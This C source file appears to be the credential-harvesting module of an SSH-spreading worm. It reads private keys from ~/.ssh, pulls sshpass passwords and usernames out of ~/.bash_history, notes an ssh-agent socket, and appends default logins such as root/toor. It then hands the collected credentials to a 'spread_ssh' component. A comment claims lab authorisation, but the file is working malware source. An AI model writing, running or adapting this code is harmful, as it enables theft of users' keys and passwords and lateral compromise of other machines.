// harvest.c — local credential + host-key harvest.
// Reads: ~/.ssh/*, ~/.bash_history, ~/.ssh/known_hosts, env SSH_*.
// Produces: candidate creds array for spread_ssh.

#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <sys/stat.h>
#include <pwd.h>

#include "../config.h"

#define HARVEST_MAX_CREDS 32

typedef struct {
    char user[64];
    char pass[128];      // empty if key-based
    char key_path[256];  // empty if pass-based
} cred_t;

static cred_t g_creds[HARVEST_MAX_CREDS];
static size_t g_cred_n = 0;

static void add_cred(const char *user, const char *pass, const char *key_path) {
    if (g_cred_n >= HARVEST_MAX_CREDS) return;
    for (size_t i = 0; i < g_cred_n; i++) {
        if (strcmp(g_creds[i].user, user) == 0 &&
            strcmp(g_creds[i].pass, pass ? pass : "") == 0 &&
            strcmp(g_creds[i].key_path, key_path ? key_path : "") == 0)
            return;
    }
    cred_t *c = &g_creds[g_cred_n++];
    snprintf(c->user, sizeof(c->user), "%s", user);
    snprintf(c->pass, sizeof(c->pass), "%s", pass ? pass : "");
    snprintf(c->key_path, sizeof(c->key_path), "%s", key_path ? key_path : "");
}

static void scan_ssh_dir(const char *dir) {
    DIR *d = opendir(dir);
    if (!d) return;
    struct dirent *e;
    while ((e = readdir(d))) {
        if (e->d_name[0] == '.') continue;
        if (strstr(e->d_name, "known_hosts")) continue;
        if (strstr(e->d_name, ".pub")) continue;
        char path[512];
        snprintf(path, sizeof(path), "%s/%s", dir, e->d_name);

        struct stat st;
        if (stat(path, &st) != 0) continue;
        if (!S_ISREG(st.st_mode)) continue;

        // private keys: 0600-ish, "PRIVATE KEY" header
        FILE *f = fopen(path, "r");
        if (!f) continue;
        char line[128] = {0};
        if (fgets(line, sizeof(line), f)) {
            if (strstr(line, "PRIVATE KEY"))
                add_cred("ubuntu", NULL, path);
        }
        fclose(f);
    }
    closedir(d);
}

static void scan_known_hosts(const char *path) {
    // just gathers hostnames — phase 2 uses this to know neighbors
    FILE *f = fopen(path, "r");
    if (!f) return;
    char line[512];
    while (fgets(line, sizeof(line), f)) {
        // format: host,ip keytype key
        char *comma = strchr(line, ',');
        if (comma) *comma = ' '; // normalize
    }
    fclose(f);
}

static void scan_bash_history(const char *path) {
    // look for: ssh user@host, sshpass -p 'x', scp ...
    FILE *f = fopen(path, "r");
    if (!f) return;
    char line[512];
    while (fgets(line, sizeof(line), f)) {
        // sshpass -p 'pass'
        char *sp = strstr(line, "sshpass -p ");
        if (sp) {
            sp += 12;
            char pass[128] = {0};
            size_t i = 0;
            if (*sp == '\'' || *sp == '"') sp++;
            while (*sp && *sp != '\'' && *sp != '"' && *sp != ' ' && i < sizeof(pass)-1)
                pass[i++] = *sp++;
            pass[i] = 0;
            if (i > 0) add_cred("ubuntu", pass, NULL);
        }
        // ssh user@host — infer user
        char *ssh = strstr(line, "ssh ");
        if (ssh) {
            char *at = strchr(ssh, '@');
            if (at) {
                char user[64] = {0};
                size_t n = 0;
                char *u = ssh + 4;
                while (u < at && n < sizeof(user)-1) user[n++] = *u++;
                user[n] = 0;
                if (n > 0) add_cred(user, NULL, NULL);
            }
        }
    }
    fclose(f);
}

int harvest_run(void) {
    struct passwd *pw = getpwuid(getuid());
    if (!pw) return -1;
    const char *home = pw->pw_dir;

    char path[512];

    // ~/.ssh/*
    snprintf(path, sizeof(path), "%s/.ssh", home);
    scan_ssh_dir(path);

    // ~/.ssh/known_hosts
    snprintf(path, sizeof(path), "%s/.ssh/known_hosts", home);
    scan_known_hosts(path);

    // ~/.bash_history
    snprintf(path, sizeof(path), "%s/.bash_history", home);
    scan_bash_history(path);

    // env SSH_AUTH_SOCK -> ssh-agent present, key paths may be loadable
    const char *sock = getenv("SSH_AUTH_SOCK");
    if (sock) add_cred("ubuntu", NULL, "agent");

    // lab defaults as last resort (ticket allows in-lab)
    add_cred("ubuntu", "ubuntu", NULL);
    add_cred("vagrant", "vagrant", NULL);
    add_cred("root", "toor", NULL);

    printf("[harvest] creds=%zu\n", g_cred_n);
    for (size_t i = 0; i < g_cred_n; i++)
        printf("  user=%-10s pass=%-8s key=%s\n",
               g_creds[i].user,
               g_creds[i].pass[0] ? "***" : "",
               g_creds[i].key_path);
    return 0;
}

// accessor for spread_ssh
const cred_t *harvest_creds(size_t *n) { *n = g_cred_n; return g_creds; }
const char *harvest_user(size_t i) { return i < g_cred_n ? g_creds[i].user : NULL; }
const char *harvest_pass(size_t i) { return i < g_cred_n ? g_creds[i].pass : NULL; }
const char *harvest_key(size_t i)  { return i < g_cred_n ? g_creds[i].key_path : NULL; }